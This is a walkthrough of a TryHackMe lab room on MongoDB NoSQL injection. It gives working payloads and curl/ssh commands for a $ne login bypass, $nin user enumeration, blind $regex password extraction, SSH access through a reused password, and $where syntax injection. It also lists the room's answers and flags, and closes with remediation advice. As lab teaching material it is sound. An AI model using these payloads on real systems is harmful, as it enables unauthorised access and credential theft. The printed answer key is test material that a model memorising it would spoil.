# TryHackMe WEB1 — Injection Module
## Room 2: NoSQL Injection

| | |
|---|---|
| **Platform** | TryHackMe |
| **Path** | Web Application Pentester Level 1 (WEB1) |
| **Module** | Injection Attacks |
| **Difficulty** | Medium |
| **Database** | MongoDB (plus a Python service for syntax injection) |
| **Goal** | Exploit MongoDB via **operator injection** (login bypass, blind data extraction) and **syntax injection** (`$where` clause) |

---

## Task 1–3 — Concepts

| Question | Answer |
|---|---|
| A group of MongoDB documents is called a | **Collection** |
| Operator filtering where a field is **not equal** to a value | **$ne** |
| `{'gender': {'$ne': 'female'}, 'age': {'$gt': '65'}}` — matching documents | **1** |
| Injection type most similar to classic SQL injection (breaks out of the query) | **Syntax** injection |
| Injection type that changes query behavior via smuggled operators (no syntax break needed) | **Operator** injection |

**Core idea:** SQL injection abuses quotes and syntax; NoSQL injection abuses **query operators** (`$ne`, `$nin`, `$regex`, `$gt`, `$where`) when user input is folded into a query/filter object.

---

## Task 4 — Operator Injection: Login Bypass

The login form posts `user` and `pass` to `login.php`, which builds a MongoDB filter directly from the request. PHP's array syntax lets you turn a string parameter into an operator object:

```
user[$ne]=x&pass[$ne]=x
```

becomes:

```json
{"user": {"$ne": "x"}, "pass": {"$ne": "x"}}
```

Both conditions match **every** document → the first user is returned → logged in.

### Exploit

```bash
curl -s -c cookies.txt "http://$T/login.php" \
  --data 'user[$ne]=x&pass[$ne]=x' -o /dev/null -w "%{redirect_url}\n"
# → redirects to /sekr3tPl4ce.php with a valid session

curl -s -b cookies.txt "http://$T/sekr3tPl4ce.php"
```

**Answer:** the first user returned is `admin` → email **`admin@nosql.int`**

---

## Task 5 — Enumerating Users with `$nin`

`$ne` always lands on the first document. To walk through all accounts, use `$nin` ("not in") to exclude users you've already found:

```bash
# exclude known users one by one — the next account is returned each time
user[$nin][]=admin&user[$nin][]=pedro&...&pass[$ne]=x
```

Repeat, adding each discovered username to the exclusion list, until no document is left.

**Answers:**
- Total accounts → **4** (`admin`, `pedro`, `john`, `secret`)
- User starting with "p" → **pedro**

---

## Task 6 — Blind Password Extraction with `$regex`

The `$regex` operator turns the login into a **blind oracle**: a successful login means the regex matched.

### Step 1 — find the password length

```bash
pass[$regex]=^.{8}$      # login succeeds → length = 8
```

### Step 2 — extract character by character

```bash
pass[$regex]=^1          # succeeds → first char = "1"
pass[$regex]=^10         # succeeds → second char = "0"
# ... walk the whole character set per position (like hangman)
```

**Answer:** `john`'s password → **`10584312`**

### Step 3 — password reuse → SSH

One recovered password (`pedro`'s) is **reused for SSH**. Log in and grab the flag:

```bash
sshpass -p "$PW" ssh pedro@$T 'id; cat ~/flag.txt'
# uid=1001(pedro) ... flag{N0Sql_n01iF3!}
```

**Answer:** final flag → **`flag{N0Sql_n01iF3!}`**

---

## Task 7 — Syntax Injection in a `$where` Clause

A second service (Python, SSH as `syntax:syntax`) looks up a user's email by building:

```python
{"$where": "this.username == '" + username + "'"}
```

Input is concatenated into a **JavaScript expression** → classic syntax injection.

### Detect

Send a single quote **`'`** — the common injection test character in SQL and NoSQL — and the app throws a verbose `pymongo` error.

### Exploit

```bash
printf "a' || '1'=='1\n" | ssh syntax@$T
# this.username == 'a' || '1'=='1'  → matches all documents
```

**Answer:** the super-secret user in the last entry → **`Syntax@Injection.FTW`**

---

## Task 8 — Conclusion

Room complete: 8 tasks, 14 answers.

---

## Answers Summary

| # | Question | Answer |
|---|---|---|
| 1 | Group of MongoDB documents | Collection |
| 2 | Not-equal operator | $ne |
| 3 | Documents matching both conditions | 1 |
| 4 | SQL-like injection type | Syntax |
| 5 | Operator-smuggling injection type | Operator |
| 6 | Email of the account you land in | admin@nosql.int |
| 7 | Number of accounts | 4 |
| 8 | User starting with "p" | pedro |
| 9 | john's password | 10584312 |
| 10 | Final flag (SSH) | flag{N0Sql_n01iF3!} |
| 11 | Super-secret user email | Syntax@Injection.FTW |

---

## Key Takeaways

1. **Operator injection needs no syntax break.** Even parameterized frameworks can leak control of the comparison if request data is merged into a filter object. Send `{"$ne": null}`, `{"$gt": ""}`, or `$regex` where a string is expected.
2. **Blind `$regex` is a full extraction primitive** — find the length, then walk each position through the charset (hangman-style).
3. **Credential reuse bridges web → host.** The password recovered from the web app was also the SSH password.
4. **`$where` is JavaScript** — concatenated user input there is classic syntax injection; avoid `$where` entirely in production.
5. **NoSQL ≠ no injection.** Different syntax, same root cause: untrusted input concatenated into queries.

---

## Remediation (defensive takeaway)

- **Validate types strictly** — a username/password must be a string; reject objects/arrays where scalars are expected.
- **Use schema validation** and allow-listed fields; never merge raw request bodies into query filters.
- **Avoid `$where` and server-side JavaScript** — it is an injection sink by design.
- **Least privilege** for the DB account, and **rate-limit** login endpoints to blunt blind regex oracles.
- **Enforce unique passwords / MFA** — password reuse turned a web bug into a shell.
